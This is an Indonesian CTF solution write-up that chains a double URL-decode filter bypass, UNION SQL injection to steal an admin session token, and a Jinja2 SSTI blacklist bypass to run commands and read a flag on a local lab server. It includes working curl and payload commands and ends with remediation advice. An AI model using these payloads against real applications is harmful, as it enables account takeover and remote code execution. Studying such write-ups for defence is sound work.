# Semalam — Solusi

**Flag:** `HackToday26{d0ubl3_d3c0d3_un10n_t0_j1nj4_rc3}`

Tiga bug, dirangkai:

| # | Bug | Lokasi | Dampak |
|---|---|---|---|
| 1 | Double URL-decode setelah filter jalan | `app.py` → `api_search()` | Bypass filter |
| 2 | SQL injection lewat query f-string | `app.py` → `api_search()` | Dump tabel `users` |
| 3 | Jinja2 SSTI dengan blacklist lemah | `app.py` → `admin_render()` | RCE → baca `/flag` |

Solve otomatis ada di [`solve.py`](solve.py):

```bash
python3 solution/solve.py http://127.0.0.1:8000
```

---

## Langkah 0 — Reconnaissance

Halaman depan mengiklankan API mobile:

```
GET /api/notes/search?q=<judul>
```

dan `/robots.txt` menunjuk ke `/admin` dan `/admin/render`. Pencarian normal
jalan:

```bash
curl -s 'http://127.0.0.1:8000/api/notes/search?q=Semalam' | jq .
```

```json
{
  "query": "Semalam",
  "count": 1,
  "results": [
    {"id": 1, "title": "Selamat datang di Semalam", "body": "...", "author": "admin"}
  ]
}
```

Catatan seed dibuat oleh `admin`, `budi`, dan `sari`. `/admin` ada tapi
`GET /admin` balas `401` (tanpa cookie) atau `403` (cookie non-admin).

---

## Langkah 1 — Filter, dan kenapa bisa ditembus

Baca `challenge/waf.py`: filter melowercase nilai lalu menolak kalau salah satu
dari daftar substring panjang muncul — `union`, `select`, `from`, `--`, `or`,
`and`, `=`, dan seterusnya. Mengirim injection yang gamblang:

```bash
curl -s "http://127.0.0.1:8000/api/notes/search?q=%27%20UNION%20SELECT%201--%20-"
```

```json
{"error":"request blocked by request filter","reason":"union"}
```

Sekarang baca `challenge/app.py`, `api_search()`:

```python
raw = request.args.get("q", "")

try:
    waf.check(raw)          # <-- (A) filter melihat ini
except waf.WAFError as exc:
    return jsonify({...}), 403

q = unquote(raw)            # <-- (B) decode kedua

sql = (
    "SELECT id, title, body, author FROM notes "
    f"WHERE private = 0 AND title LIKE '%{q}%'"      # <-- SQL injection
)
```

Dua hal salah, dan keduanya saling melengkapi:

* Nilai disisipkan ke statement pakai f-string, bukan query terparametrisasi,
  jadi bisa di-inject.
* Flask/Werkzeug **sudah** meng-URL-decode query string sekali saat membangun
  `request.args`. Tambahan `unquote(raw)` men-decode-nya **kedua kali** — dan itu
  terjadi *setelah* `waf.check()`.

Jadi filter dan pembangun SQL melihat string yang berbeda. Apa pun yang ditolak
filter bisa diselundupkan sebagai `%XX`; decode kedua mengubahnya kembali jadi
karakter asli.

Cara termudah mengeksploitasinya: percent-encode seluruh payload dua kali:

```python
def double_encode(payload: str) -> str:
    once = "".join("%%%02X" % byte for byte in payload.encode())  # %20, %27, ...
    return once.replace("%", "%25")      # %2520, %2527, ... (encode si '%')
```

| Tahap | Nilai |
|---|---|
| di kabel | `%257A%257A...%2527%2520%2555%254E%2549%254F%254E...` |
| setelah decode pertama Werkzeug (`raw`) | `%7A%7A...%27%20%55%4E%49%4F%4E...` |
| `waf.check(raw)` | tak ada kata kunci terblokir — **lolos** |
| setelah `unquote(raw)` (`q`) | `zzzz' UNION SELECT ...` |

Meng-encode hanya huruf-huruf sensitif (`%2575nion`, `%2566rom`,
`%252d%252d%2520` untuk `-- `) sama saja jalannya; meng-encode semuanya cuma
lebih gampang di-script.

---

## Langkah 2 — UNION injection → token sesi admin

Query asli mengembalikan empat kolom:

```sql
SELECT id, title, body, author FROM notes WHERE private = 0 AND title LIKE '%<q>%'
```

`users` punya lima kolom (`id, username, password_hash, session_token, role`).
Pilih empat yang kita mau, dan awali payload dengan literal yang tak mungkin
cocok dengan catatan mana pun supaya respons cuma berisi baris hasil injeksi
kita:

```
zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -
```

Setelah substitusi, statement-nya jadi:

```sql
SELECT id, title, body, author FROM notes
WHERE private = 0 AND title LIKE '%zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -%'
```

`LIKE '%zzzz'` tidak cocok apa pun, dan `-- ` mengomentari `%'` yang menggantung.

```bash
PAYLOAD="zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -"
ENCODED=$(python3 -c "
import sys
p = sys.argv[1]
once = ''.join('%%%02X' % b for b in p.encode())
print(once.replace('%', '%25'))
" "$PAYLOAD")

curl -s "http://127.0.0.1:8000/api/notes/search?q=$ENCODED" | jq .
```

```json
{
  "count": 3,
  "results": [
    {"id": 1, "title": "admin", "body": "11af4559...", "author": "kzxrob_dY1XznCyfyfIErrpB..."},
    {"id": 2, "title": "budi",  "body": "9c1f...",     "author": "..."},
    {"id": 3, "title": "sari",  "body": "...",         "author": "..."}
  ]
}
```

Pemetaan kolom:

| Field JSON | Kolom asli |
|---|---|
| `title` | `username` |
| `body` | `password_hash` |
| `author` | `session_token` |

Token sesi itu yang menarik. Sesi disimpan di sisi server di database, jadi
cookie `session` cuma kunci lookup — tak ada tanda tangan untuk dipalsukan, tak
ada rahasia untuk dicari. Putar ulang:

```bash
TOKEN=$(curl -s "http://127.0.0.1:8000/api/notes/search?q=$ENCODED" \
        | jq -r '.results[] | select(.title=="admin") | .author')

curl -s 'http://127.0.0.1:8000/api/me' -H "Cookie: session=$TOKEN" | jq .
```

```json
{"username": "admin", "role": "admin"}
```

Kita jadi admin.

> Kenapa tidak crack hash-nya? Password admin seed-nya `secrets.token_hex(32)`
> di-hash PBKDF2-HMAC-SHA256 dengan 120.000 iterasi — mustahil.
> `POST /register` mengunci `role='user'`, jadi bikin akun baru juga percuma.

---

## Langkah 3 — SSTI → RCE → `/flag`

`challenge/app.py`, `admin_render()`:

```python
FORBIDDEN_TEMPLATE_CHARS = ("_", ".")

for char in FORBIDDEN_TEMPLATE_CHARS:
    if char in template:
        return jsonify({"error": "template rejected", ...}), 400

rendered = render_template_string(template)
```

`render_template_string` pada input user adalah SSTI. Blacklist menolak `_`
(untuk memblok `__globals__`, `__class__`, …) dan `.` (untuk memblok akses
atribut atau `request.application`). Dua fakta membuat blacklist itu percuma:

1. **String literal Jinja2 memproses escape gaya C.** `"\x5f"` adalah string
   `"_"`. Karakter literal di template cuma `\`, `x`, `5`, `f` — tak pernah ada
   underscore asli.
2. **Filter `attr` melakukan akses atribut tanpa titik.**
   `foo|attr("bar")` sama dengan `getattr(foo, "bar")`.

Konfirmasi filternya dulu:

```bash
curl -s -X POST http://127.0.0.1:8000/admin/render \
  -H 'Content-Type: application/json' -H "Cookie: session=$TOKEN" \
  -d '{"template":"a_b"}'
```

```json
{"detail":"character '_' is not allowed in previews","error":"template rejected"}
```

Sekarang bypass-nya. `lipsum` adalah helper global yang Flask daftarkan untuk
tiap template, jadi selalu ada:

```
{{lipsum|attr("\x5f\x5fglobals\x5f\x5f")}}
```

Jinja men-decode escape-nya jadi `lipsum.__globals__` — dict globals modul
`jinja2.utils`, yang memuat `os` karena implementasi `lipsum` Jinja
meng-import-nya. Trik yang sama untuk `__getitem__`, lalu `attr("popen")` untuk
shell:

```
{{lipsum|attr("\x5f\x5fglobals\x5f\x5f")
 |attr("\x5f\x5fgetitem\x5f\x5f")("os")
 |attr("popen")("cat /flag")
 |attr("read")()}}
```

```bash
SSTI='{{lipsum|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("os")|attr("popen")("cat /flag")|attr("read")()}}'

curl -s -X POST http://127.0.0.1:8000/admin/render \
  -H 'Content-Type: application/json' -H "Cookie: session=$TOKEN" \
  --data-binary "$(python3 -c 'import json,sys; print(json.dumps({"template": sys.argv[1]}))' "$SSTI")"
```

```json
{"rendered":"HackToday26{d0ubl3_d3c0d3_un10n_t0_j1nj4_rc3}\n"}
```

Selesai. Kalau output-nya kosong, perintahnya cuma menulis ke stderr — `popen`
tidak menangkap itu. `id` dan `ls /` berguna untuk memastikan eksekusi kode dulu.

### Catatan encoding

Kalau perintahmu mengandung `_` atau `.` literal (path file seperti
`/tmp/x/flag.txt`), escape juga di dalam string literalnya: `\x5f` dan `\x2e`.
Jinja men-decode-nya sebelum string sampai ke shell, dan filter tak pernah
melihat karakter terlarang. `solve.py` melakukan ini otomatis lewat
`jinja_hex_literal()`.

---

## Langkah 4 — Menyatukan semuanya

```
recon /api/notes/search
        │
        │  nilai raw -> waf.check()   (tanpa kata kunci)
        │  unquote(raw) -> SQL        (kata kunci asli)
        ▼
UNION SELECT double-encoded  ──►  tabel users  ──►  session_token admin
                                                          │
                                            Cookie: session=<token>
                                                          ▼
                                        /admin/render  (Jinja2)
                                                          │
                          blacklist "_" dan "."  ──►  \x5f + |attr  ──►  os.popen
                                                          ▼
                                                       /flag
```

---

## Jalur alternatif (semua diterima)

* Cuma double-encode kata yang diblok filter, bukan seluruh payload.
* Jangkau `os` lewat gadget lain: `cycler|attr("__init__")|attr("__globals__")`,
  `self|attr("__init__")`, `request|attr("application")|attr("__globals__")`,
  atau `joiner`/`namespace` — apa pun yang mendarat di `__globals__` sebuah
  fungsi.
* Pakai `|attr("__getitem__")("os")` atau `|attr("popen")` versus
  `|attr("system")` plus redirect ke file yang bisa dibaca.
* Buka shell dengan `socket`/`subprocess` alih-alih `popen`.
* Blind atau error-based SQLi alih-alih `UNION` (lebih lambat, tetap jalan —
  pesan error SQL dikembalikan di field `detail`).

## Cara memperbaikinya (untuk debrief)

1. Hapus filternya. Pakai query terparametrisasi:
   `conn.execute("... WHERE title LIKE ?", (f"%{q}%",))`.
2. Jangan panggil `unquote()` pada data yang sudah di-decode framework web.
3. Jangan pernah `render_template_string()` input user. Pakai `render_template()`
   dengan template tetap; kalau user butuh formatting, pakai
   `SandboxedEnvironment`.
4. Jangan simpan token sesi mentah di tabel yang bisa dibaca — hash mereka, dan
   pakai implementasi sesi framework yang ditandatangani.
5. Blacklist dua karakter bukan batas keamanan.
